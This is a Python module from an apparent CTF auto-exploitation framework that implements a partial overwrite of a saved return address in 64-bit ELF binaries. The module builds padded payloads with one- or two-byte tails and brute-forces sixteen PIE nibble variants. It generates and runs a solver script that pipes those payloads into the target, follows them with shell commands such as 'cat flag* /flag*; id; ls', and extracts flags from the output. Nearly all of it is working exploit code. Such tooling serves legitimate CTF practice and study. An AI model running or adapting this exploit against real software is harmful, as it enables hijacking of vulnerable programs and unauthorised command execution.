"""1-2 byte saved-RIP partial overwrite.

A bounded stack sink that stops 1-3 bytes past the saved return address cannot
deliver a ROP chain or a pivot, but it can still flip the low byte(s) of the
saved RIP into the win function. That is the classic partial overwrite: the
stack family's margin trick, wired as its own strategy so the pivot row can
decline cleanly and this row picks the frame up.

Tails are pure cores. Non-PIE targets know the full win address, so the
1-byte and exact 2-byte writes cover it. Under PIE, bits 12-15 of the win
address depend on the load base, so the retry loop walks all 16 high-nibble
variants (1/16 odds per try) after the first exact guess.
"""

from __future__ import annotations

import json
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_rop_syscall import _DEFAULT_PATTERN
from triage_web.autopwn.strat_srop import is_pie

FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")
CMDS = b"cat flag* /flag* 2>/dev/null; id; ls\n"


# ---------------------------------------------------------------------------
# pure payload cores
# ---------------------------------------------------------------------------


def partial_one_byte(win: int) -> bytes:
    """Low byte of the win address; the saved RIP keeps bits 8 and up."""
    return bytes([win & 0xFF])


def partial_two_byte(win: int) -> bytes:
    """Two-byte exact write: bits 0-15 of the win address."""
    return bytes([win & 0xFF, (win >> 8) & 0xFF])


def partial_two_byte_variants(win: int) -> list[bytes]:
    """All 16 high-nibble guesses of the 2-byte partial.

    Under PIE, bits 12-15 of the win address depend on the load base; bits 0-11
    are base-independent page offset, so each variant fixes a high nibble and
    keeps the known low 12 bits. The retry loop walks all 16 (1/16 odds per
    try), exact guess first.
    """
    low = win & 0xFF
    low_nibble = (win >> 8) & 0x0F
    exact = (win >> 8) & 0xF0
    variants = [bytes([low, exact | low_nibble])]
    for high in range(16):
        nib = high << 4
        if nib == exact:
            continue
        variants.append(bytes([low, nib | low_nibble]))
    return variants


def partial_tails(win: int, *, pie: bool) -> list[bytes]:
    """Retry tails for the partial overwrite, exact guess first.

    non-PIE: the full win address is known, so the 1-byte and exact 2-byte
    writes cover the cases. PIE: the 16 high-nibble variants.
    """
    return partial_two_byte_variants(win) if pie else [partial_one_byte(win), partial_two_byte(win)]


def partial_payloads(offset: int, win: int, *, pie: bool) -> list[tuple[str, bytes]]:
    """(mode, payload) pairs in retry order; padding fills up to the ret slot."""
    return [
        (f"2byte_pie_{i}" if pie else f"{len(t)}byte", b"A" * offset + t)
        for i, t in enumerate(partial_tails(win, pie=pie))
    ]


# ---------------------------------------------------------------------------
# solve
# ---------------------------------------------------------------------------


@dataclass
class PartialResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    mode: str | None = None
    script: str = ""


_SCRIPT_IMPORTS = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
def attempt(payload):
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(OUT, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(payload)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(CMDS)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(OUT, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def run_all():
    if not os.access(EXE, os.X_OK):
        try:
            os.chmod(EXE, 0o755)
        except OSError:
            pass
    for mode, payload in PAYLOADS:
        if time.monotonic() > DEADLINE:
            return None
        out = attempt(payload)
        text = out.decode("utf-8", "replace")
        if text:
            sys.stdout.write(text)
            sys.stdout.flush()
        hit = re.search(PATTERN, text)
        if hit:
            return {"mode": mode, "flag": hit.group(0)}
    return None


hit = run_all()
if hit:
    sys.stdout.write("PTL-HIT " + json.dumps(hit) + "\\n")
else:
    sys.stdout.write("PTL-MISS\\n")
"""


def _build_script(exe: str, work: str, pattern: str, payloads: list[tuple[str, bytes]], budget: float) -> str:
    head = [
        _SCRIPT_IMPORTS,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        "PAYLOADS = json.loads(" + repr(json.dumps([[m, p.hex()] for m, p in payloads])) + ")",
        f"CMDS = {CMDS!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='ptlout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


def _needs_retry(out: bytes, proc) -> bool:
    """True when the run crashed before printing any verdict marker."""
    text = out.decode("utf-8", "replace")
    if "PTL-MISS" in text or "PTL-HIT" in text:
        return False
    return proc.runnable and not proc.timed_out


def solve_partial(
    path: str,
    *,
    flag_pattern: str | None = None,
    timeout: float = 120.0,
) -> PartialResult:
    res = PartialResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        res.reason = f"unreadable target: {exc}"
        return res
    if raw[:4] != b"\x7fELF" or raw[4] != 2:
        res.reason = "not a 64-bit ELF"
        return res
    e_machine = struct.unpack_from("<H", raw, 0x12)[0]
    if e_machine != 62:
        res.reason = f"unsupported machine for partial overwrite: e_machine={e_machine}"
        return res

    from triage_web.autopwn import strat_pivot

    probe = strat_pivot.probe_pivot(path)
    if probe is None or probe.stack_cap is None or probe.est_offset is None:
        res.reason = "no bounded stack sink with a measurable return offset"
        return res
    if not (probe.est_offset < probe.stack_cap <= probe.est_offset + 3):
        res.reason = (
            f"bounded sink cap {probe.stack_cap} vs ret offset {probe.est_offset}: the partial "
            "window needs the cap 1-3 bytes past the return slot"
        )
        return res

    from triage_web.analysis import has_win_name
    from triage_web.loader import BinaryLoader

    try:
        ldr = BinaryLoader(path)
    except Exception as exc:
        res.reason = f"target did not load: {exc}"
        return res
    try:
        wins = [(addr, name) for name, addr in ldr.get_functions() if addr and has_win_name(name)]
    finally:
        ldr.close()
    if not wins:
        res.reason = "no win function in the image to partial-overwrite into"
        return res
    win, win_name = sorted(wins)[0]
    pie = is_pie(raw)
    payloads = partial_payloads(probe.est_offset, win, pie=pie)
    res.log.append(
        f"ret at ~+{probe.est_offset}, cap {probe.stack_cap}; win {win_name}() at {win:#x}; "
        f"{len(payloads)} tail(s) ({'PIE 1/16 variants' if pie else 'exact non-PIE'})"
    )

    pattern = flag_pattern or _DEFAULT_PATTERN
    staged_dir = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        script = _build_script(exe, work, pattern, payloads, timeout)
        res.script = script
        proc = run_script(script, timeout=timeout)
        out = proc.stdout + proc.stderr
        if _needs_retry(out, proc):
            res.log.append("run output carried no verdict marker; one retry with the same script")
            proc = run_script(script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("PTL-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        if hits:
            meta = json.loads(hits[-1][8:])
            res.mode = meta.get("mode")
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    else:
        res.reason = f"no partial tail landed on the win function locally; output tail: {tail!r}"
    return res
